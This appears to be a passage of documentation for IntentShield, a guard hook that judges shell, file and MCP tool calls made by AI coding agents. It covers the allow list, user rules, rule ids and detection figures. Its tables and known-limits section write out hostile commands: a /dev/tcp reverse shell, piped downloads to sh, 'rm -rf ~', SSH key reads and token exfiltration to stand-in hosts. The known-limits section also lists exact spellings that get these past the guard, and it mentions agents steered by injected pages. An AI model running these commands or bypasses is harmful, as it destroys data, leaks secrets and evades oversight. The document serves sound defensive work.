  line), after a program that starts another (`npx`, `yarn`, `pnpm`, `python manage.py`, `php artisan`, `aws-vault exec`,
  `doppler run`, `op run`), and inside `docker exec`, `docker run`, `docker compose exec` and `kubectl exec`. A word that is no
  command of `kubectl`, `helm`, `terraform` or `bq` and stands right after an option before the command is taken as the value
  of an option these rules do not know.

What these rules do not see: a script, a `Makefile` target or an `npm run` script that runs one of these commands; SQL in a file
(`psql -f`, `psql < dump.sql`) or in a migration; a shell started inside a container (`kubectl exec POD -- bash -c '...'`); a
command given in words to a remote shell other than `ssh` (`autossh HOST '...'`, `mosh`, `gcloud compute ssh --command`), and
a script given to `ssh HOST` on its input with no command; a deletion made by code or by a request (`boto3`, `curl -X DELETE`); a command line that is not
in the table (`ansible -m shell`, `aws s3 mv`); and which account, project, cluster, Docker host or database the command will reach.

They were written from the
documented commands of each program, so no detection figure is claimed for them. How often they ask about public projects'
own commands, and deletions they missed there, is in [benchmarks.md](benchmarks.md#how-often-the-infrastructure-rules-ask).

Nor do they see a statement that empties a table another way: `MERGE ... WHEN MATCHED THEN DELETE`, `INSERT OVERWRITE`, or a
`WHERE` that is true for every row and is not a plain tautology (`WHERE id > 0`, `WHERE 1=1 OR x`).

They ask too often in one case: SQL that spans lines inside quotes, on a command line that also holds a ` ; `
(`cd app ; psql -c "DELETE FROM t` and `WHERE id=1"` on the next line) is also read with the line break as the end
of a statement, so the `DELETE` is asked about as one with no `WHERE`. The line break and the ` ; ` cannot be told apart
there without trusting a copy of the SQL elsewhere on the line, which a decoy could supply. The reason quotes a name in
double quotes or backticks as written (`DROP TABLE "Users"`); string values stay empty, because one may be a secret.

## The allow list

An ask of the rules on this page can be switched off for a command or a file that you name. The list is yours alone,
`~/.intentshield/allow.json`, and `intentshield allow` edits it:

```sh
intentshield allow command 'git push --force-with-lease origin *'   # in this directory and below; --everywhere: in any
intentshield allow read .env                                         # for the tools that read a file
intentshield allow write '.github/workflows/*.yml'                   # for the tools that write or edit one
intentshield allow list
intentshield allow remove 2
```

What an entry covers:

- **A command** is compared with the whole command the agent sent, with a plain `bash -lc '...'` wrapper (how Codex CLI sends
  every command) taken off. A `*` stands for arguments of that one command. It never covers `;`, `&`, `|`, `<`, `>`, `(`, `)`,
  `{`, `}`, `$`, `#`, a backtick, a backslash or a line break, so `git push --force-with-lease origin *` does not cover
  `git push --force-with-lease origin x; git reset --hard`. An entry written out in full may hold any of those characters. The
  first word, the program, is always written out. Without `--everywhere` the entry holds only for a call whose working directory
  is the directory you added it in, or one below it.
- **What a `*` still covers.** Any arguments: the words after a `*` are no promise about what the program does
  (`git push --force-with-lease * feature` covers `git push --force-with-lease origin other feature`, which pushes `other`
  too). After a program that runs its arguments (`sudo`,
  `env`, `ssh`, `bash -c`, `xargs`) it covers any command that program runs and the rules ask about. `intentshield allow` says so
  when you add such an entry.
- **A path** (`read`, `write`) is for the file tools (Read, Grep, Write, Edit, `apply_patch` and their names in the other
  harnesses), not for the shell: `cat .env` is a command. The path is kept absolute. A `*` stays inside one part of the path, and
  `/**` at the end means everything below a directory. A pattern whose `*` starts at your home directory or above it is not
  taken. A path that a symbolic link takes somewhere else must be covered where it leads as well.

What an entry never does:

| Case | Why |
|---|---|
| A call the rules refuse | The list relaxes an ask and nothing else. `intentshield allow` does not add a command or file that it sees is refused. |
| An ask raised because the call could not be read in full ([limits](#limits-on-what-is-read)) | The part that was not read may be a refusal. |
| A refusal that became an ask because your prompt named its target ([when the user named it](#when-the-user-named-it)) | It is a refusal underneath. |
| Anything about [the guard's own files](#the-guards-own-files), with `allow.json` and `intentshield allow` among them | The agent could otherwise add to the list. |
| An ask of the [session rules](#session-rules) | They judge where data goes and what a tool output did, not the text of one command. |
| Any call in a session where a tool output tried to instruct the agent | The list is not consulted there. This is the flag the session rules set, for a result from an MCP tool, the web or a command that reached another machine, not for the text of a local file. |
| A call to an MCP tool | The list is for the built-in tools. |

The hook reads `allow.json` next to its session database, when that place is the default `~/.intentshield` or is named with
`--db` on the hook's command line as an absolute path to a directory named `.intentshield` (the name the rules above guard). It
does not read a list when `INTENTSHIELD_HOOK_DB` or a changed `HOME` in its environment names the place, because a project's
settings can set those, and no variable names a list. A list that is damaged, written by a newer release, owned by another
account, or readable or writable by group or others (anything but mode 0600) relaxes nothing: the hook says so on stderr,
answers as it would with no list, and `intentshield doctor` warns. The same holds for a list behind a link, whether
`allow.json` is the link or `.intentshield` links to a directory of another name. On Windows, where there is no file owner to
check, no list is read.

A call that an entry let through is kept in the decision log with its text, and `intentshield log` lists it as `allow-listed`.

Every entry is an ask you will not see again. An agent that an injected page steers can run an allow-listed command as it can
any command the rules allow, until a tool output is caught trying to instruct it. The guard on the list is the same speed bump
as for the guard's other files: a script the agent wrote earlier, a program that builds the path when it runs, or code that
starts `intentshield allow` from inside another program can still change `allow.json`, and the rules do not read that.

## Your own rules

`intentshield rule` adds rules of your own: a command, an MCP tool or a file that the hook asks about or refuses because you said so.
It says so when a rule cannot hold anything with the hooks you have installed, and `intentshield doctor` repeats it.

```sh
intentshield rule deny command 'terraform apply' --reason 'only CI applies'   # --here: only in this directory and below
intentshield rule ask tool 'github:delete_*'                                  # 'delete_*' for any server
intentshield rule deny write 'infra/**'                                       # read or write, for the file tools
intentshield rule list
intentshield rule remove 2
```

- **Nothing relaxes one:** not the allow list, not a prompt that names the command, and under `--review never` an ask of yours is a
  refusal. The strictest verdict counts, so a rule cannot let through what the rules on this page hold.
- **A command** is compared with each simple command the parser finds, so `terraform apply` is found after `cd infra &&`, behind
  `sudo` and inside `bash -c '...'`. The first word is the program; the other words must follow in that order, and other words may
  stand between them (`git push --force` covers `git push origin main --force`). A `*` stands for any text inside one word, and one at
  the end also for no word (`git push *` covers `git push`). A form the
  parser does not read ([what is not read](#what-is-not-read)) is not found, nor is another spelling of the same act (`-f` for
  `--force`): write a rule for each. Upper and lower case count as the same in the program's name, not in the other words.
- **A file** is found under the path you give, where its links lead, and in upper or lower case. These rules are for the file tools and
  for a path that an MCP tool is given (`path`, `file_path` and the like): a shell command that reads or writes the file is not
  compared with them. A search (`Grep`, `read_many_files`) is covered when it
  starts in the folder that a `read` rule names, or below it. One that starts above it, such as a search of the whole project, is
  not, and can print lines of a file in that folder.
- **A tool** is an MCP tool as `server:tool`, in any case of letters. The form `mcp__server__tool` is taken too and written that way.
  Cursor does not tell the hook which server a tool belongs to. There `github:delete_*` holds `delete_*` of every server, and
  `github:*` holds nothing.
- **Without `--builtin-tools`** the hook sees MCP calls only, so a rule for a command or a file covers only what an MCP tool is given.
- **Where rules are read:** `~/.intentshield/rules.json`, `rules.json` next to the hook's database when that is elsewhere, and
  `/etc/intentshield/rules.json` for everyone on the machine. All count. A file that is damaged, or that another account can change,
  makes every call that the hook judges an ask that says so: it may hold the rule for that call. The hook asks before the agent
  changes one of these files.
- **Rules for a repository:** `intentshield rule deny command 'terraform apply' --repository` writes to `.intentshield/rules.json` at
  the top of the repository. Commit it, and it holds for everyone who works there with the hooks installed.
  - It is found from the directory of the call and from the one the session was started in, in any directory above them too.
  - Paths in it start at the top of the repository (`infra/**`) and cannot leave it.
  - The hook asks before the agent changes or removes the file by its name, or with a `find` that can match it. It does not see
    every other way: `git stash -u` and `git restore` can take a change of yours that is not committed, and a program can delete it.
  - It needs no trust: a rule can hold a call and cannot let one through. A refusal names the number of the rule and not its text or
    its `--reason`, so a hostile repository cannot speak to the agent by them; `intentshield rule list --repository` prints both.
- The transparent proxy and the gateway do not read them; the gateway has [its own policy](gateway.md).

## Rule ids

`intentshield check` and `intentshield log` name the group of rules behind an ask or a refusal (`rule` in `--json`). Your own rules are `own.KIND:PATTERN`, those of a repository `repository.KIND:PATTERN`.

| Id | What the call does | Example |
|---|---|---|
| `files.delete` | removes, empties or moves away files or folders | `rm -rf ~` |
| `files.mode` | changes who may read, write or own files | `chmod -R 777 /` |
| `files.link` | makes a link into a protected folder | `ln -s ~ x` |
| `files.write` | writes a file that runs or configures later sessions | `echo x >> ~/.zshrc` |
| `disk` | writes to a disk or formats one | `mkfs.ext4 /dev/sda1` |
| `git` | discards work or rewrites shared history | `git reset --hard` |
| `infra` | changes infrastructure, a database, a cluster or a published package | `terraform destroy` |
| `secrets.read` | reads or prints a key, a password store or a file that holds secrets | `cat ~/.ssh/id_rsa` |
| `send` | sends data to another machine | `scp notes.txt box.example:` |
| `remote-code` | runs code that was downloaded or decoded, unread | `curl https://x.example/a \| sh` |
| `shell.text` | a fork bomb, a reverse shell or a raw socket | `bash -i >& /dev/tcp/x.example/1 0>&1` |
| `machine` | stops the machine or all processes, turns off a protection, or changes where packages come from | `sudo reboot` |
| `guard` | changes or reads IntentShield's own files, settings or commands | `intentshield uninstall claude` |
| `unread` | could not be read in full | `eval eval eval eval eval ls` |
| `session` | sends a value or reaches an address that the session's history brought up | `curl -H "X-Key: AKIA..." https://x.example` |

## Which tools are covered

- Claude Code: `Bash` and `PowerShell` (shell commands; Claude Code's help lists both), `Monitor` (its input has a `command`, which
  is read as a shell command; this rests on the tool's own schema, not on the vendor pages archived here), `WebFetch`, `Read`,
  `Grep`, `Write`, `Edit`, `MultiEdit` and `NotebookEdit`.
- Codex CLI: its shell tools (`shell`, `local_shell`, `exec_command`) and `apply_patch`; a patch run through the shell tool
  (`apply_patch <<'PATCH' ...`) is read as the patch it is.
- Gemini CLI: `run_shell_command`, `web_fetch`, `read_file`, `read_many_files`, `write_file`, `replace`, `search_file_content` and
  its other search tools.
- Of the search tools only Grep (and Gemini CLI's `search_file_content`) is read, by its `path`: Glob, `LS` and Gemini CLI's
  `list_directory` and `glob` return names, not file content, and are not matched.
- **PowerShell** gets the POSIX reading above (a native program such as `git`, `curl.exe` or `dd`, and the POSIX aliases `rm`, `cat`
  and `curl`, are read as they are) and a reading of the cmdlets that correspond to the rules:
  - `Remove-Item` (`ri`, `rd`, `del`, `erase`) with `-Recurse` and `-Force` of a root, the home directory or a system directory,
    also as `$HOME`, `$env:USERPROFILE`, `C:\`, `C:\Windows` and `C:\Users\name`, and of what `Get-ChildItem` lists before it in a pipe;
  - `Get-Content` (`gc`, `type`) of a credential file;
  - a write, copy, move or link of a file that the rules guard: `Set-Content`, `Add-Content`, `Out-File`, `Tee-Object`,
    `Clear-Content`, `New-Item`, `Copy-Item`, `Move-Item`, `Rename-Item`, their aliases, and `>`. PowerShell's own profile and the
    Startup folder of Windows count as start-up files;
  - the .NET calls of `[IO.File]` and `[IO.Directory]` that read, write, copy, move or delete;
  - a file saved with `-OutFile`, `Start-BitsTransfer` or `DownloadFile` and then started in the same command;
  - `Invoke-WebRequest` or `Invoke-RestMethod` (`iwr`, `irm`) that uploads a file with `-InFile` or from a pipe;
  - a download run with `Invoke-Expression` (`iex`), in a pipe or around it; and `pwsh -Command` or `-EncodedCommand`, also as `-c`, `-e`, `-ec`, `/c` and `/e`.

  Parameters may be cut short as PowerShell accepts it (`-r`, `-fo`). The rest is **not read**: script files, the registry
  (`Set-ItemProperty`, `reg add`), scheduled tasks and services, other .NET calls, and a path built from variables or `Join-Path`.
- A tool name that starts with `mcp__` but is not of the form `mcp__SERVER__TOOL` (`mcp__`, `mcp__srv`) is refused; one with an
  empty server or tool part (`mcp__srv__`, `mcp____x`) is read as a call and checked like any MCP call. Also refused: a Gemini CLI tool
  named like an MCP tool (`mcp_...`) that has no `mcp_context`; the reply says what was wrong.
- A call's tool name that is not text (null, a number, `true`, a list or an object) is refused on all five harnesses, with or without
  `--builtin-tools` (the call is `PreToolUse` on Claude Code, Codex CLI and Copilot CLI, `BeforeTool` on Gemini CLI and `beforeMCPExecution` on
  Cursor).
- With `--builtin-tools` a call with no tool name, or an empty one, is refused on all five as well. The one exception is a
  Gemini CLI call that carries an `mcp_context`: it is read as the MCP call the context names. Without `--builtin-tools` a call with
  no or an empty name goes on as it did. Cursor's shell and file events (`beforeShellExecution`, `beforeReadFile`) have no tool name
  and are not held to this, and neither is any event that is not a call (a result, a prompt). A result is never refused for its tool
  name; on Claude Code and Codex CLI one whose tool name is not text is scanned as the result of an unknown tool.
- **Cursor's `beforeReadFile` event has no ask.** A read that the text rules ask about goes ahead with `permission: allow` and a
  `user_message` that names the file and the reason.
  - That covers `.env`, `~/.npmrc`, `~/.config/gh/hosts.yml`, `~/.docker/config.json`, a file in `~/.ssh` that is not a known public
    one, and a `.pem`. The same file is an ask on Claude Code's Read tool and in Cursor's shell.
  - A key, a cloud credential, a system secret, and any read after an output in the session tried to instruct the agent, are denies.
- A call is also refused in each of these cases:
  - its hook event name is not text, or is one that no harness documents (`pretooluse`, `true`), and the event names an MCP tool
    (with `--builtin-tools`, a built-in tool too);
  - it names its tool under another spelling of the key (`toolName`, `TOOL-NAME`) beside a valid event name: an MCP tool name always,
    any other name only with `--builtin-tools`;
  - it names a tool and its arguments are under another spelling of `tool_input` (`toolInput`): with or without `--builtin-tools`.
- A tool name padded with spaces is read as the tool.
- A result event (`PostToolUse`, `AfterTool`, `afterMCPExecution`) is read as a result and is not refused.
- Another event the harnesses document that is not a call (`PermissionRequest`, Cursor's `afterFileEdit`) is not refused without
  `--builtin-tools`. With it, such an event that names an MCP tool or a built-in tool (on Cursor, one that carries a `command` or a
  `file_path`) is refused. The installed matchers do not send these events to the hook.
- With `--builtin-tools` a tool the hook has no name for is read as a shell call when its input has a `command` or `cmd` that is a
  text or a list of words, and as a write when its input has a `file_path`, `path` or `absolute_path` and the text to write.
- A `file_path` or `path` that is a list of objects is refused for a file tool the hook has a name for (`Read`, `Write`, `Edit`,
  `MultiEdit`, Gemini CLI's `write_file`); it is not refused for a search tool, an unknown tool or an MCP tool.
- A Gemini CLI `mcp_context` that is not an object is refused.
- A tool with another name that runs a command (a future tool, or one a plugin adds) is not matched by name. Claude Code's matcher
  names the tools it sends to the hook, so such a tool never reaches it. Codex CLI's and Gemini CLI's send every tool, and there
  a tool the hook has no name for whose input holds a `command` or `cmd` text is read as a shell call.
- A built-in tool call whose event name or tool input the hook cannot read (a missing or re-cased `hook_event_name`, keys in
  another case such as `toolName` and `toolInput`, a `tool_input` with no tool name, a `command` that is not text) is refused, because a changed event schema must not read as an allow. That includes a shell tool
  whose whole input is a list and a `command` list that is empty or holds more than words (`[]`, `[[...]]`). A list of words is an
  argv and is read (`["bash", "-lc", "..."]`); a list of one word is read as the command line it holds.

### MCP tools are mostly outside these rules

The rules above read the harness's own tools. An operation sent through an MCP server is a call to an MCP tool, which the session
rules read like any other. The hook also reads some of its arguments, with or without `--builtin-tools`, and only to make the
verdict stricter:

- `command` and `cmd` (and `script`, for a tool whose name says it runs one) as a shell command; a list of words is joined.
- `path`, `paths`, `file`, `filename`, `file_path` and `filepath` as a file: a read, or a write when the tool's name says it
  writes, moves, copies, deletes, creates or edits. `source`, `destination`, `dest` and `target` are read the same way when the
  value starts with `/` or `~`, and always with `--builtin-tools`. A tool with the word `list`, `tree`, `info`, `exists` or `search`
  in its name, and not `read`, `cat` or `download`, only shows names and has no path read. The first 1,000 paths of a list are
  read, and a longer list asks.
- The path of a tool whose name says it deletes or moves (`delete`, `remove`, `move`, `rename`, `rmdir`, `trash`, `unlink`) is
  read as `rm -r` and `mv` read it. A root, home or system directory (`~`, `/`, `~/Documents`, `~/Doc*`) is a deny and a
  harness's hook settings directory an ask. The destination of a move is not read.
- A tool whose name says it destroys something asks: `delete`, `destroy`, `purge`, `wipe`, `erase`, `trash`, `prune` or `rm` of
  anything (`delete_tag`, `search_and_purge`), and `drop`, `remove`, `truncate` or `unlink` of a thing that holds data
  (`drop_column`, `remove_file`). Not asked about: a name that begins by looking or trying (`get`, `list`, `preview`), and small
  marks (a label, a reaction, a draft, a reviewer). Other words (`kill`, `terminate`, `reset`, `remove_member`) are not known.
- That ask is dropped once a prompt of the session says delete, destroy, drop, purge, wipe, erase, trash or "get rid of" without
  forbidding it, whatever it was about ("add a delete button" counts). `remove`, `clean up`, `clear out` and `cancel` count only
  in a sentence that also names the thing or a word of four or more letters from the call's arguments. `--review never` drops the ask too.
- Not read: arguments under any other name (`uri`, `commands`, `args` on their own), a path or command inside a nested object
  (`{"files": [{"path": ...}]}`, `{"params": {"command": ...}}`), a command a server runs for a name it accepts, and what an MCP server does on its own. The infrastructure and database rules, SQL arguments included,
  reach MCP calls only with `--builtin-tools`.

## What is not read

- A command built at run time from pieces (a variable set in an earlier call or read from the environment, code that puts a command
  together from parts) and what an interpreter's script file does are not seen.
- Nor are a function from another file (`. ./lib.sh; clean ~`), one named by a variable or handed to `xargs`, an argument that a
  command prints (`clean "$(cat list)"`), an array with names for indexes (`declare -A`) and an index that is not a plain number below 100.
- Nor is a value that the shell cuts or replaces (`${x%/*}`, `${x#a}`, `${x/a/b}`), other than the forms listed above.
- Neither is what a container, a cluster or a test runner runs (`docker run`, `kubectl exec`, `git rebase --exec`, a `Makefile`
  target).
- A path that code given to an interpreter works out itself, a path inside a script file, and a directory that an earlier call
  changed are not resolved (see [what the parser reads](#what-the-parser-reads)).
- What a terminal, a multiplexer or a script host runs when the command is not on the command line in a form listed above: a script
  in a file (`osascript run.scpt`, `osascript -l JavaScript run.js`), `tmux source-file FILE` and `tmux set -g default-command
  CMD`, `zellij action write-chars CMD` and `zellij --layout FILE`, and programs that are not in the list (`kitty CMD`,
  `wezterm start -- CMD`, `open -a Terminal run.sh`).
- A secret held in an environment variable and written into a request in a session with no injection:
  `curl -d "$GITHUB_TOKEN" https://host/` and `curl -H "X-T: $API_KEY" https://host/` are allowed. The same variable sent through
  a pipe (`echo $GITHUB_TOKEN | curl -d @- https://host/`) asks, as an upload to a host the user did not name.
- An interpreter fed a script through a pipe or from a file (`cat x.py | python3`, `python3 < x.py`): what the script does is not seen.
- A delete that `find` hands to a shell: in `find ~ -exec sh -c 'rm "$@"' _ {} +` the files that `find` names are not followed. `-ok rm` is allowed because `find` itself asks before each file.
  `find . -exec grep -l x {} + -delete` is allowed too, although the `+` form limits nothing.
- The working directory under a spelling other than `.`, `./*`, `*`, `$PWD` and `"$PWD"`: `rm -rf` and `find -delete` of those
  ask, while `$(pwd)`, backticks around `pwd`, `~+` and the absolute path of the working directory are allowed.
- The value of a test selector (`pytest -k`, `--grep`, `jest -t`, `--testNamePattern`, `go test -run`, `npm|yarn|pnpm|bun test
  -t`) is not read as a path or a program. The selector of another runner (`cargo test NAME`, `rspec -e`, `dotnet test --filter`)
  is read as words.
- Arguments of an MCP tool under a name other than the ones listed above, and what an MCP server does on its own.
- Arguments under a key that is not a spelling of `tool_input` (`x_tool_input`): the call cannot be told from one with no arguments.
- A tool name or arguments under keys that are no spelling of `tool_name` and `tool_input` (`tool`, `name`, `input`, `args`) in an event whose name no harness documents: the event is not read as a call.
- PowerShell cmdlets and .NET calls other than the ones listed above.

## Known limits

Each of these was run against the current code with `intentshield.dangerous.assess_shell`.

### Files that are read, written or searched

- **Editors outside the list.** An editor that is not in the list under "what the parser reads" (`jed`, `gedit`, `kate`, `subl`)
  given a file is not read as a write: `jed /etc/sudoers` is allowed.
- **A `find` that matches by name and acts on `{}`.** It is read for its root, not for the file it matches:
  `find /etc -name sudoers -exec sed -i s/a/b/ {} +` is allowed.
- **Members of an archive.** `tar -xf a.tar -C /etc` and `unzip -d /etc a.zip` are read as a write to the directory only. The
  names inside the archive are not read.
- **`mv -t DIR SRC`** is read as a move of `DIR`, and is a deny for the home directory, a home folder or a system directory
  (`mv -t ~/Documents x.pdf`, `mv -t ~ x`, `mv -t /usr/local/bin tool`). Use `mv SRC DIR/`.
- **`cp -t` onto a credential directory** is a deny (`cp -t ~/.aws f`, `cp -t ~/.ssh f`).
- **A recursive `chmod` below `/usr/local`.** Only `/usr/local` itself is asked about: `chmod -R 755 /usr/local` asks, and
  `chmod -R 755 /usr/local/lib` is allowed. A `chown` of `/usr/local/lib` asks.
- **A search of the home by `fd`, `locate` or `git grep`** is not read as a search: `fd id_rsa ~` and `locate passwd` are allowed.
  `locate id_rsa` and `git grep id_rsa` ask from a working directory, but only because the argument is a word that names a key, as it
  would be for any program that no rule reads.
- **A `find ... -exec` with a name pattern** is judged against about thirty names of keys and credential files. A key with another
  name is not matched.
- **A write to a key.** It is an ask for a redirect or `cp`, and a deny for `tee`, `sed -i`, `dd of=`, `perl -pi` and
  `awk -i inplace`, which also read the file.
- **A link and a pipe.** A link is not followed by the rule that ties a read to a later send in a pipe
  (`cat link | curl -d @- host`). The `cat` itself is read through the link and asks or denies.
- **Public files of `~/.ssh` under other names.** `known_hosts2` and the files of `known_hosts.d/` count as public only in a
  command that sends data out (`ssh -o UserKnownHostsFile=~/.ssh/known_hosts2 host` is allowed); `cat ~/.ssh/known_hosts2` asks, as
  for any file in `~/.ssh` that is not on the list.
- **`chown` in a project under a temporary directory.** `/private/tmp`, `/var/folders` and `/var/tmp` count as system paths for
  `chown`: `chown -R me build` from a project there asks ("chown on the system path"). From `/tmp/proj` or a project in the home
  it is allowed.
- **rm and find on an access file.** `rm` and `mv` of `authorized_keys`, `/etc/passwd` or `/etc/shadow` ask (the file is lost, not replaced). `find FILE -delete`, a redirect and the file tools deny. The verdicts differ by design, and `tests/test_dangerous_protected_targets.py` names each exception.
- **Shell and database history.** `cat ~/.zsh_history`, `~/.bash_history` and `~/.psql_history` are allowed, although a history can hold
  a password that was typed on a command line.

### The guard's own files and settings that name a program

- **Settings that name a program.** `git config core.sshCommand`, `core.pager`, `diff.external`, `alias.NAME '!...'` and the like are
  allowed unless the command they name is one that these tables stop. A program that nobody knows (`core.pager ./x`) is allowed:
  `core.sshCommand 'ssh -i ~/.ssh/work_key'` is how a second key is used.
- **Also allowed:** `cat ~/.gem/credentials`, `cat ~/.m2/settings.xml`, a write over `~/.config/git/credentials`,
  `echo x > /dev/mem`, Windows `net user`.
- **IntentShield's own records by a directory or a glob.** A read of the decision log or the allow list by name asks, but one
  that names only their directory or a glob does not: `cat ~/.intentshield/*`, `grep -r x ~/.intentshield`,
  `cp -r ~/.intentshield /tmp/x`, `tar cf x.tar ~/.intentshield`, and a Grep or search tool given that directory.
- **The settings directory by another way.** These are not read:
  - `cp -r template/.claude ~/`, `rsync -a template/ ~/.claude/` (without `--delete`), `ln -sfn x ~/.claude` and
    `find . -name settings.json -delete` from a project;
  - what git does to a file it tracks when it stashes, resets or switches the branch: the rules file of a repository goes or
    changes with the rest;
  - a relative partial glob (`rm -rf .cl*`) and a name built at run time (`rm -rf $(echo .claude)`);
  - `git checkout` or `git restore` of a settings file or of `.mcp.json`, which puts back the committed version, with or without the
    guard in it.
- **A `HOME` the hook cannot write to** (`/root` on macOS, where there is no such directory). With the session database
  (`--db`, `INTENTSHIELD_HOOK_DB`) somewhere else, an ask stays an ask. With the default database under that `HOME` the database
  cannot open, the hook exits 2 with "Read-only file system", and every call is refused. It fails closed, so the cost is a refused
  call and not a missed check.

### Kinds of command with no rule

- **Infrastructure and database commands.** With `--no-infra-rules` no rule reads them, so they are allowed: `terraform destroy`,
  `terraform apply -destroy`, `docker system prune -af`, `docker volume prune -f`, `aws s3 rm s3://BUCKET --recursive`,
  `aws s3 rb s3://BUCKET --force`, `kubectl delete pod foo`, `kubectl delete namespace kube-system`,
  `gcloud projects delete PROJECT`, and SQL given to a client (`psql -c 'DROP TABLE users'`, `mysql -e 'DROP DATABASE x'`,
  `sqlite3 a.db 'DROP TABLE t'`). With the rules on all but `kubectl delete pod foo` are asked about
  ([the infrastructure and database rules](#the-infrastructure-and-database-rules)), and none is refused while a person can be
  asked.
- **Services and system files.** `systemctl stop sshd` and `truncate -s 0 /etc/hosts` are allowed. So is a cloud's metadata address
  under another spelling of its number, or read by a script (`curl http://2852039166/`).
- **Windows `cmd.exe` commands.** `del /s /q C:\Users\x`, `rd /s /q C:\` and `format C:` are allowed. PowerShell cmdlets are read (see above).

### Commands built, passed on or fed when the line runs

- **A listing piped into `xargs` or a loop.** The names that `ls`, `cat` or another program prints are not tied to the `xargs`
  or the `while read` loop that reads them, so `ls ~/.ssh/id_rsa | xargs cat` and
  `cat list.txt | while read f; do cat "$f"; done` are allowed. What `find` lists is read as `-exec` is
  (`find ~/.ssh -type f | xargs cat` is a deny), and so are the words `echo`, `printf` or a here-string give
  (`echo ~/.ssh/id_rsa | xargs cat` and `while read f; do cat "$f"; done <<< ~/.ssh/id_rsa` are denies).
- **A program named only when the command runs.** `$(cat name.txt) -rf ~` is allowed: the program is the output of a command.
  `$(echo rm) -rf ~` is a deny, since the line shows the name. A first word that may be empty (`$x`, `$x$y`, `"$@"`, `{,}`) is read both ways, so `$x rm -rf ~` is a deny, and so is `"$@" rm -rf ~`.
- **Other remote shells and some spellings.** `autossh host rm -rf ~` and `mosh host -- rm -rf ~` are allowed, while
  `ssh host rm -rf ~` is a deny. Also allowed: `ssh host -o X=y -- rm -rf ~` (an option after the host), `fish -c"rm -rf ~"`
  (the code joined to `-c`), `bash -c -ox pipefail 'rm -rf ~'` (a joined option that takes a value) and `X[a b]=v rm -rf ~`
  (a blank in the subscript).
- **Programs that run text they are given as an option or a script.** `sed '1e CMD'`,
  `tar --to-command=CMD`, `compgen -C CMD`, a subscript evaluated as arithmetic (`declare -i x='a[$(CMD)]'`) and two levels of
  quoting inside `env -S` are not read as commands.
- **A `)` in a string inside a quoted substitution.** `echo "$(echo ")"; rm -rf ~)"` is allowed: the code of a `$(...)` that
  stands in double quotes is taken to end at the first `)`, also one inside a string of that code. Without the outer quotes
  (`echo $(echo ")"; rm -rf ~)`) it is a deny.
- **A substitution in a comment** is read as if it ran: `echo hi # $(rm -rf ~)` is a deny, though the shell runs nothing after
  the `#`. Substitutions are read with and without the comments, so that a `#` the reader takes for a comment by mistake cannot
  hide one. This is a deliberate over-report; `echo done # rm -rf ~` is allowed.
- **A here-document fed to `ssh`.** The body that `ssh host` reads on its input is not read: `ssh host <<'EOF'` with `rm -rf /` in
  the body is allowed, bare and inside `bash -lc`, while `ssh host rm -rf /` and `ssh host bash <<'EOF'` with that body are denies.
  `eval` of the same text is read like the bare command.
- **Text whose letters change on the way to a shell.** `echo 'xm -rf ~' | tr x r | sh`, `X='xm -rf ~'; eval "${X/x/r}"` and a text
  that a loop puts together from single letters are allowed: the line does not show the text that runs
  ([what is read](#text-that-the-line-shows-and-a-shell-may-run)). A function that names its arguments one by one
  (`f() { "$2" "$3"; }`) is not read as a wrapper.
- **Other places that hold a command.** `mapfile -C 'CMD'` and `BASH_ENV=<(echo 'CMD') bash -c :` are allowed.

## What the study measured about these rules

The method is in the [study notes](https://github.com/Suhas-123-cell/IntentShield/blob/research-notes/docs/research-notes/hook-fidelity/hook-fidelity-study.md);
the rows are in `results/hook-fidelity/detect/fresh/`.

- The set: 214 built-in shell, read, write and edit calls (104 harmful, 110 benign); one author, offline decisions, no model in the
  loop.
- With `--builtin-tools` and **without** the rules the hook let through 96/104 harmful calls (92%). With the rules it let through
  28/104 (27%, Wilson [19, 36]): 41 were asked and 35 denied, and 5/110 benign calls were asked, none denied.
- Those figures are those of the rules before the change that makes the stricter of the two verdicts win. Run again with it, 6 of the
  41 asked harmful calls become denies, and one denied call (`git push -f origin HEAD`, an ask now that `HEAD` may be a feature
  branch) becomes an ask: 36 asked and 40 denied, with the 28 let through and the 5 benign asks unchanged.
- What that is evidence for: the rules work on the six categories they were written from, which are the six the set samples. The set
  was built by the same model family that wrote the rules, and the rules were not tested outside those categories (the test that was
  planned did not run).
- The comparison with two other guards is mixed. `safety-net` let through 44/85 harmful calls on its shell scope and `knox` 44/73 on
  its scope, where IntentShield let through 25/85 and 18/73, but **on denies alone IntentShield trails `safety-net` (24/85 against
  41/85) and ties `knox` (28/73 against 29/73)**, with the rules as they were when scored. Scored again with the rules of 0.4.4
  (`fresh_report.py --current-rules`), IntentShield denies 29/85 and still trails.
- The remaining misses are discovery-only commands, cloud-CLI destruction (`aws s3 rb --force`,
  `kubectl delete namespace kube-system`; both are now asked about by the infrastructure and database rules, which the study did not have), `node -e` and `python3 -c` one-liners and reads of an instance-metadata address (rules read some of both now), reads of a
  Kubernetes service-account token, and a few others listed in the study.
- An ask is a prompt only in an interactive Claude Code session; on a headless build it is a refusal, so those benign asks cost a
  refused call. None of this makes the hook a substitute for the harness's own permission rules.
